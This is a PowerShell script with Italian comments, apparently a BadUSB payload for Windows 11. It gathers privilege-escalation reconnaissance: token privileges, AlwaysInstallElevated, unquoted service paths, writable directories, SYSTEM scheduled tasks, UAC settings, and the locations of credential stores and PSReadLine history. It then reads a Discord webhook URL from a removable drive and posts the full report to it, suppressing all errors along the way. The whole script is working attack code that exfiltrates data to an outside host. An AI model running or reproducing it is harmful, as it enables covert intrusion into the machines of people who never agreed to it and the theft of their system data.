# e_report_formatted.ps1 - WIN11 standard-user recon, output pronto per Discord
# (embed + blocchi markdown, nessun taglio: ogni sezione e' un embed separato)
# Pubblicabile su GitHub (nessun segreto): raw main -> e_report_formatted.ps1
# Scrive %TEMP%\e_report.txt (testo) E %TEMP%\e_report.json (array di embed pronti).

$ErrorActionPreference = 'SilentlyContinue'

function Sec([string]$title, [string]$body, [int]$color = 3092790) {
    if (-not $body -or $body.Trim().Length -eq 0) { $body = '_n/d_' }
    # Discord: description max 4096. Trunco a 4090 con nota.
    if ($body.Length -gt 4090) { $body = $body.Substring(0, 4080) + "`n... [troncato]" }
    return @{ title = $title; description = $body; color = $color }
}

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$u = "$env:USERDOMAIN\$env:USERNAME"
$hostname = $env:COMPUTERNAME
$os = (Get-CimInstance Win32_OperatingSystem | ForEach-Object { "$($_.Caption) $($_.Version) (build $($_.BuildNumber))" })

# ---------- Raccolta dati ----------
$privLines = @()
$whoami = (whoami /priv 2>$null)
foreach ($l in ($whoami -split "`r?`n")) {
    if ($l -match 'SeDebug|SeBackup|SeRestore|SeTakeOwnership|SeImpersonate|SeAssignPrimary|SeLoadDriver|SeCreateToken') {
        $privLines += ($l -replace '\s{2,}', ' | ').Trim()
    }
}
$privBody = if ($privLines.Count) { ($privLines -join "`n") } else { 'nessun privilegio rilevante' }

$aie = @()
$aie += "HKLM: " + (Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer' -Name AlwaysInstallElevated -ErrorAction SilentlyContinue).AlwaysInstallElevated
$aie += "HKCU: " + (Get-ItemProperty 'HKCU:\Software\Policies\Microsoft\Windows\Installer' -Name AlwaysInstallElevated -ErrorAction SilentlyContinue).AlwaysInstallElevated
$aieBody = $aie -join "`n"

$svc = @()
foreach ($s in (Get-CimInstance Win32_Service | Where-Object { $_.PathName -match '^"?[^"]+\s' -or $_.PathName -match 'ProgramData' -or $_.PathName -match 'Temp' })) {
    $svc += "- **$($s.Name)** [$($s.StartMode)] $($s.PathName)"
}
$svcBody = ($svc -join "`n")

$wr = @()
foreach ($d in @("$env:ProgramData","$env:TEMP","$env:LOCALAPPDATA","C:\Windows\Temp","C:\Program Files","C:\Program Files (x86)")) {
    if (-not (Test-Path $d)) { continue }
    $p = Join-Path $d ("wt_" + [guid]::NewGuid().ToString("N").Substring(0,6))
    try { [IO.File]::WriteAllText($p,"t"); Remove-Item $p -Force; $wr += "OK  $d" } catch { $wr += "NO  $d" }
}
$wrBody = ($wr -join "`n")

$tasks = @()
$sch = schtasks /query /fo LIST /v 2>$null
if ($sch) {
    $buf = @(); $cur = $null
    foreach ($l in ($sch -split "`r?`n")) {
        if ($l -match '^\s*TaskName:\s*(.+)$') { $cur = @{ name = $matches[1].Trim() } }
        elseif ($l -match '^\s*Run As User:\s*(.+)$' -and $cur) { $cur.user = $matches[1].Trim() }
        elseif ($l -match '^\s*Task To Run:\s*(.+)$' -and $cur) {
            $cur.run = $matches[1].Trim()
            if ($cur.user -match 'SYSTEM|Administrators') { $tasks += "- **$($cur.name)** - $($cur.user) -> $($cur.run)" }
        }
    }
}
$tasksBody = if ($tasks.Count) { ($tasks | Select-Object -First 25) -join "`n" } else { 'nessun task SYSTEM rilevato leggibile' }

$uac = @()
$uac += "EnableLUA: " + (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' -Name EnableLUA -ErrorAction SilentlyContinue).EnableLUA
$uac += "ConsentPromptBehaviorAdmin: " + (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System' -Name ConsentPromptBehaviorAdmin -ErrorAction SilentlyContinue).ConsentPromptBehaviorAdmin
$uacBody = $uac -join "`n"

$cred = @()
foreach ($p in @("$env:APPDATA\Microsoft\Credentials","$env:LOCALAPPDATA\Microsoft\Credentials","$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine")) {
    if (Test-Path $p) {
        $cred += "**$p** ($((Get-ChildItem $p -Force -ErrorAction SilentlyContinue).Count) file)"
    }
}
$credBody = if ($cred.Count) { $cred -join "`n" } else { 'nessuna superficie trovata' }

$net = @()
foreach ($cfg in (Get-NetIPConfiguration 2>$null)) {
    $ip = ($cfg.IPv4Address.IPAddress -join ', ')
    $gw = ($cfg.IPv4DefaultGateway.NextHop -join ', ')
    $net += "- $($cfg.InterfaceAlias): $ip  (gw $gw)"
}
$net += "Proxy: $env:HTTP_PROXY $env:HTTPS_PROXY"
$netBody = $net -join "`n"

# ---------- Costruzione embed ----------
$embeds = @()
$embeds += Sec "(HOST) $hostname - $u" (@"
**Admin:** $(if($isAdmin){'OK SI'}else{'NO NO'})
**OS:** $os
**Report:** $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')
"@) $(if($isAdmin){15548997}else{3092790})

$embeds += Sec "[PRIV] Privilegi" $privBody
$embeds += Sec "[AIE] AlwaysInstallElevated" $aieBody
$embeds += Sec "[SVC] Servizi non quotati / ProgramData / Temp" $svcBody
$embeds += Sec "[WR] Directory scrivibili" $wrBody
$embeds += Sec "[TASK] Task con Run As User SYSTEM/Admin" $tasksBody
$embeds += Sec "[UAC] UAC" $uacBody
$embeds += Sec "[CRED] Credenziali / token del proprio utente" $credBody
$embeds += Sec "[NET] Rete" $netBody

# ---------- Report testo (per compatibilita) ----------
$txt = @()
foreach ($e in $embeds) { $txt += $e.title; $txt += $e.description; $txt += '' }
$txt = $txt -join "`r`n"
Set-Content -Path (Join-Path $env:TEMP 'e_report.txt') -Value $txt -Encoding UTF8

# ---------- JSON pronto per webhook ----------
$json = $embeds | ConvertTo-Json -Depth 6
Set-Content -Path (Join-Path $env:TEMP 'e_report.json') -Value $json -Encoding UTF8

# ---------- Webhook: letto da un file di testo nella stessa cartella del payload ----------
# Priorita': X:\badusb\text.txt (o text.md), altrimenti qualunque .txt/.md in X:\badusb\ che contenga
# l'URL (quindi va bene anche il 40_...txt stesso). Dischi removibili.
$hook = $null
try {
  $dirs = @()
  foreach ($d in [IO.DriveInfo]::GetDrives()) {
    if ($d.DriveType -ne 'Removable') { continue }
    $b = $d.Name + 'badusb'
    if (Test-Path $b) { $dirs += $b }
  }
  foreach ($b in $dirs) {
    foreach ($name in @('text.txt','text.md','cred.md.txt')) {
      $p = Join-Path $b $name
      if (Test-Path $p) {
        $t = Get-Content $p -Raw -ErrorAction SilentlyContinue
        if ($t -match 'https://discord\.com/api/webhooks/[0-9]+/[A-Za-z0-9_\-]+') { $hook = $matches[0]; break }
      }
    }
    if ($hook) { break }
    foreach ($f in (Get-ChildItem $b -File -ErrorAction SilentlyContinue | Where-Object { $_.Extension -match 'txt|md' })) {
      $t = Get-Content $f.FullName -Raw -ErrorAction SilentlyContinue
      if ($t -match 'https://discord\.com/api/webhooks/[0-9]+/[A-Za-z0-9_\-]+') { $hook = $matches[0]; break }
    }
    if ($hook) { break }
  }
} catch { }

if ($hook) {
  try {
    $body = '{"embeds":' + (Get-Content (Join-Path $env:TEMP 'e_report.json') -Raw -Encoding UTF8) + '}'
    Start-Sleep -Milliseconds 800
    Invoke-RestMethod -Uri $hook -Method POST -ContentType 'application/json' -Body ([Text.Encoding]::UTF8.GetBytes($body)) -TimeoutSec 45 | Out-Null
    'posted-ok' | Out-File (Join-Path $env:TEMP 'e_err.txt') -Encoding ascii
  } catch {
    ('post-err: ' + $_.Exception.Message) | Out-File (Join-Path $env:TEMP 'e_err.txt') -Encoding ascii
  }
} else {
  'no-webhook' | Out-File (Join-Path $env:TEMP 'e_err.txt') -Encoding ascii
}
